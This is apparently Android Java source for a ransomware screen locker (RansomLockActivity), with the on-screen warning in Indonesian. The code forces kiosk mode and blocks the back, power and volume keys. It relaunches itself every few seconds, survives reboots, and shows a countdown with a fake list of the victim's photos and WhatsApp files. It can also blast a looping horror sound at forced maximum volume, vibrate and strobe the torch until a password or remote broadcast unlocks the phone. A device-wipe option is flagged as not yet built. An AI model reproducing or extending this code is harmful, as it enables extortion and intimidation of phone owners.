package com.ezax.agent;

import android.animation.ObjectAnimator;
import android.app.Activity;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.graphics.Bitmap;
import android.media.AudioAttributes;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.media.RingtoneManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.text.TextUtils;
import android.util.Log;
import android.view.KeyEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.EditText;
import android.widget.ProgressBar;
import android.widget.TextView;
import android.widget.Toast;

public class RansomLockActivity extends Activity {
    private static final String TAG = "JXR_RANSOM";
    public static RansomLockActivity instance;
    private static final String PREFS = "JaxPrefs";
    private static final String K_ACTIVE = "ransom_active";
    private static final String K_END = "ransom_end_ts";
    private static final String K_PASS = "ransom_password";
    private static final String K_WARN = "ransom_warning";
    private static final String K_SHOW = "ransom_show_countdown";
    private static final String K_FLASH = "ransom_warning_flash";
    private static final String K_WIPE = "ransom_auto_reset";
    private static final String K_TOGGLES = "ransom_toggles_json";

    private boolean unlocked = false, receiverRegistered = false;
    private long endTs = 0;
    private String password = "", warning = "";
    private boolean showCountdown = true, warningFlash = true, autoReset = false;
    private boolean kiosk = true, overlay = true, relaunch = true, blockNotif = true;
    private boolean soundOn = false, volOn = false, vibrateOn = false, strobeOn = false;
    private boolean flashPhase = false;

    private Handler tickHandler = new Handler(Looper.getMainLooper());
    private Runnable tickRunnable;
    private Handler flashHandler = new Handler(Looper.getMainLooper());
    private Runnable flashRunnable;
    private Handler relaunchHandler = new Handler(Looper.getMainLooper());
    private Runnable relaunchRunnable;

    private MediaPlayer soundPlayer;
    private Vibrator vibrator;
    private android.hardware.camera2.CameraManager cameraManager;
    private String torchId;
    private Handler strobeHandler = new Handler(Looper.getMainLooper());
    private Runnable strobeRunnable;
    private Handler volHandler = new Handler(Looper.getMainLooper());
    private Runnable volRunnable;
    private boolean volLock = false;

    private TextView tvHh, tvMm, tvSs, tvMs, tvWarning, tvFileList;
    private View countdownBox, flashOverlay;
    private EditText etPass;

    private BroadcastReceiver unlockReceiver = new BroadcastReceiver() {
        @Override public void onReceive(Context context, Intent intent) { finishAndUnlock(); }
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        instance = this;
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
                | WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_SECURE);

        Intent in = getIntent();
        boolean fromBoot = !in.hasExtra("timer");
        if (fromBoot) {
            SharedPreferences p = getSharedPreferences(PREFS, MODE_PRIVATE);
            if (!p.getBoolean(K_ACTIVE, false)) { finish(); return; }
            endTs = p.getLong(K_END, 0);
            password = p.getString(K_PASS, "");
            warning = p.getString(K_WARN, "");
            showCountdown = p.getBoolean(K_SHOW, true);
            warningFlash = p.getBoolean(K_FLASH, true);
            autoReset = p.getBoolean(K_WIPE, false);
            String tj = p.getString(K_TOGGLES, "");
            parseToggles(tj);
        } else {
            long timer = in.getLongExtra("timer", 300);
            password = in.getStringExtra("password") != null ? in.getStringExtra("password") : "";
            warning = in.getStringExtra("warning") != null ? in.getStringExtra("warning") : "HP Anda terkunci.";
            autoReset = in.getBooleanExtra("auto_reset", false);
            showCountdown = in.getBooleanExtra("show_countdown", true);
            warningFlash = in.getBooleanExtra("warning_flash", true);
            kiosk = in.getBooleanExtra("kiosk", true);
            overlay = in.getBooleanExtra("overlay", true);
            relaunch = in.getBooleanExtra("relaunch", true);
            blockNotif = in.getBooleanExtra("blocknotif", true);
            soundOn = in.getBooleanExtra("sound", false);
            volOn = in.getBooleanExtra("vol", false);
            vibrateOn = in.getBooleanExtra("vibrate", false);
            strobeOn = in.getBooleanExtra("strobe", false);
            endTs = System.currentTimeMillis() + timer * 1000L;
            savePrefs();
        }

        try { if (kiosk) startLockTask(); } catch (Exception e) {}

        try {
            if (Build.VERSION.SDK_INT >= 33)
                registerReceiver(unlockReceiver, new IntentFilter("UNLOCK_SCREEN_ACTION"), Context.RECEIVER_NOT_EXPORTED);
            else registerReceiver(unlockReceiver, new IntentFilter("UNLOCK_SCREEN_ACTION"));
            receiverRegistered = true;
        } catch (Exception e) {}

        showSplash();
    }

    private void parseToggles(String tj) {
        kiosk = true; overlay = true; relaunch = true; blockNotif = true;
        soundOn = false; volOn = false; vibrateOn = false; strobeOn = false;
        if (tj == null || tj.isEmpty()) return;
        try {
            org.json.JSONObject t = new org.json.JSONObject(tj);
            kiosk = t.optBoolean("kiosk", true);
            overlay = t.optBoolean("overlay", true);
            relaunch = t.optBoolean("relaunch", true);
            blockNotif = t.optBoolean("blocknotif", true);
            soundOn = t.optBoolean("sound", false);
            volOn = t.optBoolean("vol", false);
            vibrateOn = t.optBoolean("vibrate", false);
            strobeOn = t.optBoolean("strobe", false);
        } catch (Exception e) {}
    }

    private void savePrefs() {
        try {
            org.json.JSONObject t = new org.json.JSONObject();
            t.put("kiosk", kiosk); t.put("overlay", overlay); t.put("relaunch", relaunch);
            t.put("blocknotif", blockNotif); t.put("sound", soundOn); t.put("vol", volOn);
            t.put("vibrate", vibrateOn); t.put("strobe", strobeOn);
            getSharedPreferences(PREFS, MODE_PRIVATE).edit()
                    .putBoolean(K_ACTIVE, true)
                    .putLong(K_END, endTs)
                    .putString(K_PASS, password)
                    .putString(K_WARN, warning)
                    .putBoolean(K_SHOW, showCountdown)
                    .putBoolean(K_FLASH, warningFlash)
                    .putBoolean(K_WIPE, autoReset)
                    .putString(K_TOGGLES, t.toString())
                    .apply();
        } catch (Exception e) {}
    }

    private void clearPrefs() {
        getSharedPreferences(PREFS, MODE_PRIVATE).edit()
                .remove(K_ACTIVE).remove(K_END).remove(K_PASS).remove(K_WARN)
                .remove(K_SHOW).remove(K_FLASH).remove(K_WIPE).remove(K_TOGGLES).apply();
    }

    private void showSplash() {
        setContentView(R.layout.activity_ransom_splash);
        ProgressBar pb = findViewById(R.id.ransom_splash_progress);
        TextView pct = findViewById(R.id.ransom_splash_percent);
        ObjectAnimator anim = ObjectAnimator.ofInt(pb, "progress", 0, 100);
        anim.setDuration(2600);
        anim.start();
        Handler h = new Handler(Looper.getMainLooper());
        for (int i = 0; i <= 100; i += 10) {
            final int val = Math.min(100, i);
            h.postDelayed(() -> { try { pct.setText(val + "%"); } catch (Exception e) {} }, (long) (2600 * i / 100));
        }
        h.postDelayed(() -> { if (!unlocked) showLock(); }, 2700);
    }

    private void showLock() {
        setContentView(R.layout.activity_ransom_lock);
        tvHh = findViewById(R.id.ransom_tv_hh);
        tvMm = findViewById(R.id.ransom_tv_mm);
        tvSs = findViewById(R.id.ransom_tv_ss);
        tvMs = findViewById(R.id.ransom_tv_ms);
        tvWarning = findViewById(R.id.ransom_warning_text);
        tvFileList = findViewById(R.id.ransom_file_list);
        countdownBox = findViewById(R.id.ransom_countdown_box);
        flashOverlay = findViewById(R.id.ransom_flash_overlay);
        etPass = findViewById(R.id.ransom_password);

        if (tvWarning != null) tvWarning.setText(warning);
        if (!showCountdown && countdownBox != null) countdownBox.setVisibility(View.GONE);
        if (tvFileList != null) {
            String[] files = {"DCIM/Camera/IMG_20261229_001.jpg", "DCIM/Camera/VID_20261228_014.mp4",
                    "WhatsApp/media/IMG-20261227-WA0001.jpg", "WhatsApp/media/VID-20261226-WA0002.mp4",
                    "Android/data/com.whatsapp/files/msgstore.db", "Documents/tugas_final.pdf",
                    "Download/laporan.pdf", "Pictures/Screenshots/Screenshot_20261225.png"};
            StringBuilder sb = new StringBuilder();
            for (String f : files) sb.append("• ").append(f).append("\n");
            tvFileList.setText(sb.toString());
        }

        View btnBuka = findViewById(R.id.ransom_btn_buka);
        if (btnBuka != null) btnBuka.setOnClickListener(v -> attemptUnlock());
        View btnHubungi = findViewById(R.id.ransom_btn_hubungi);
        if (btnHubungi != null) btnHubungi.setOnClickListener(v -> {
            Toast.makeText(this, "Chat admin segera hadir", Toast.LENGTH_SHORT).show();
        });

        if (blockNotif) applyHideUi();
        applyToggles();
        startTicking();
        startRelaunchWatchdog();
    }

    private void applyHideUi() {
        try {
            getWindow().getDecorView().setSystemUiVisibility(
                    View.SYSTEM_UI_FLAG_FULLSCREEN | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                            | View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                            | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION | View.SYSTEM_UI_FLAG_LAYOUT_STABLE);
        } catch (Exception e) {}
    }

    private void applyToggles() {
        if (volOn) startVolumeWatchdog();
        if (vibrateOn) startVibrate();
        if (soundOn) startSound();
        if (strobeOn) startStrobe();
    }

    private void startTicking() {
        if (tickRunnable != null) tickHandler.removeCallbacks(tickRunnable);
        tickRunnable = new Runnable() {
            @Override public void run() {
                if (unlocked) return;
                long now = System.currentTimeMillis();
                long rem = endTs - now;
                if (rem < 0) rem = 0;
                updateCountdown(rem);
                if (rem <= 10000 && warningFlash) {
                    if (!flashPhase) {
                        flashPhase = true;
                        startWarningFlash();
                    }
                }
                if (rem <= 0) {
                    // FASE 1: wipe belum dipasang -> unlock aman
                    finishAndUnlock();
                    return;
                }
                tickHandler.postDelayed(this, 50);
            }
        };
        tickHandler.post(tickRunnable);
    }

    private void updateCountdown(long remMs) {
        long totalSec = remMs / 1000;
        long hh = totalSec / 3600;
        long mm = (totalSec % 3600) / 60;
        long ss = totalSec % 60;
        long ms = (remMs % 1000) / 10;
        if (tvHh != null) tvHh.setText(String.format("%02d", hh));
        if (tvMm != null) tvMm.setText(String.format("%02d", mm));
        if (tvSs != null) tvSs.setText(String.format("%02d", ss));
        if (tvMs != null) tvMs.setText(String.format("%02d", ms));
    }

    private void startWarningFlash() {
        if (flashRunnable != null) flashHandler.removeCallbacks(flashRunnable);
        flashRunnable = new Runnable() {
            boolean red = false;
            @Override public void run() {
                if (unlocked) return;
                try {
                    if (flashOverlay != null) {
                        red = !red;
                        flashOverlay.animate().alpha(red ? 0.55f : 0f).setDuration(120).start();
                    }
                } catch (Exception e) {}
                flashHandler.postDelayed(this, 400);
            }
        };
        flashHandler.post(flashRunnable);
    }

    private void startSound() {
        try {
            soundPlayer = MediaPlayer.create(this, R.raw.suara_horor);
            if (soundPlayer != null) { soundPlayer.setLooping(true); soundPlayer.start(); }
        } catch (Exception e) {}
    }

    private void startVibrate() {
        try {
            vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
            if (vibrator != null && vibrator.hasVibrator()) {
                long[] pat = {0, 800, 400};
                if (Build.VERSION.SDK_INT >= 26) vibrator.vibrate(VibrationEffect.createWaveform(pat, 0));
                else vibrator.vibrate(pat, 0);
            }
        } catch (Exception e) {}
    }

    private void startStrobe() {
        try {
            cameraManager = (android.hardware.camera2.CameraManager) getSystemService(Context.CAMERA_SERVICE);
            if (cameraManager == null) return;
            String[] ids = cameraManager.getCameraIdList();
            if (ids.length == 0) return;
            torchId = ids[0];
            strobeRunnable = new Runnable() {
                boolean on = false;
                @Override public void run() {
                    if (unlocked) return;
                    try { on = !on; cameraManager.setTorchMode(torchId, on); } catch (Exception e) {}
                    strobeHandler.postDelayed(this, 200);
                }
            };
            strobeHandler.post(strobeRunnable);
        } catch (Exception e) {}
    }

    private void startVolumeWatchdog() {
        if (volLock) return;
        volLock = true;
        volRunnable = new Runnable() {
            @Override public void run() {
                try {
                    AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                    if (am != null) {
                        int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                        if (am.getStreamVolume(AudioManager.STREAM_MUSIC) < max)
                            am.setStreamVolume(AudioManager.STREAM_MUSIC, max, 0);
                    }
                } catch (Exception e) {}
                if (volLock) volHandler.postDelayed(this, 400);
            }
        };
        volHandler.post(volRunnable);
    }

    private void startRelaunchWatchdog() {
        if (!(kiosk || overlay || relaunch)) return;
        relaunchRunnable = new Runnable() {
            @Override public void run() {
                if (unlocked) return;
                try {
                    if (!isFinishing()) {
                        Intent i = new Intent(RansomLockActivity.this, RansomLockActivity.class);
                        i.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                        startActivity(i);
                    }
                } catch (Exception e) {}
                relaunchHandler.postDelayed(this, 2500);
            }
        };
        relaunchHandler.postDelayed(relaunchRunnable, 2500);
    }

    private void attemptUnlock() {
        if (unlocked) return;
        String input = etPass != null ? etPass.getText().toString() : "";
        if (!TextUtils.isEmpty(password) && input.equals(password)) {
            finishAndUnlock();
        } else {
            try {
                if (vibrator == null) vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
                if (vibrator != null) {
                    if (Build.VERSION.SDK_INT >= 26) vibrator.vibrate(VibrationEffect.createOneShot(300, VibrationEffect.DEFAULT_AMPLITUDE));
                    else vibrator.vibrate(300);
                }
            } catch (Exception e) {}
            Toast.makeText(this, "Password salah", Toast.LENGTH_SHORT).show();
        }
    }

    @Override public void onBackPressed() { }

    @Override public boolean onKeyDown(int keyCode, KeyEvent event) {
        if (kiosk && (keyCode == KeyEvent.KEYCODE_VOLUME_UP || keyCode == KeyEvent.KEYCODE_VOLUME_DOWN || keyCode == KeyEvent.KEYCODE_POWER)) return true;
        return super.onKeyDown(keyCode, event);
    }

    public boolean isBlockVol() { return kiosk || volOn; }
    public boolean isBlockPower() { return kiosk; }

    private void stopAll() {
        try { tickHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { flashHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { relaunchHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { strobeHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { volHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        volLock = false;
        try { if (cameraManager != null && torchId != null) cameraManager.setTorchMode(torchId, false); } catch (Exception e) {}
        try { if (soundPlayer != null) { soundPlayer.stop(); soundPlayer.release(); soundPlayer = null; } } catch (Exception e) {}
        try { if (vibrator != null) vibrator.cancel(); } catch (Exception e) {}
    }

    private void finishAndUnlock() {
        if (unlocked) return;
        unlocked = true;
        stopAll();
        clearPrefs();
        try { stopLockTask(); } catch (Exception e) {}
        finish();
    }

    public static boolean finishIfRunning() {
        if (instance != null) {
            instance.runOnUiThread(() -> instance.finishAndUnlock());
            return true;
        }
        return false;
    }

    @Override protected void onDestroy() {
        super.onDestroy();
        if (instance == this) instance = null;
        stopAll();
        if (receiverRegistered) { try { unregisterReceiver(unlockReceiver); } catch (Exception e) {} }
    }
}
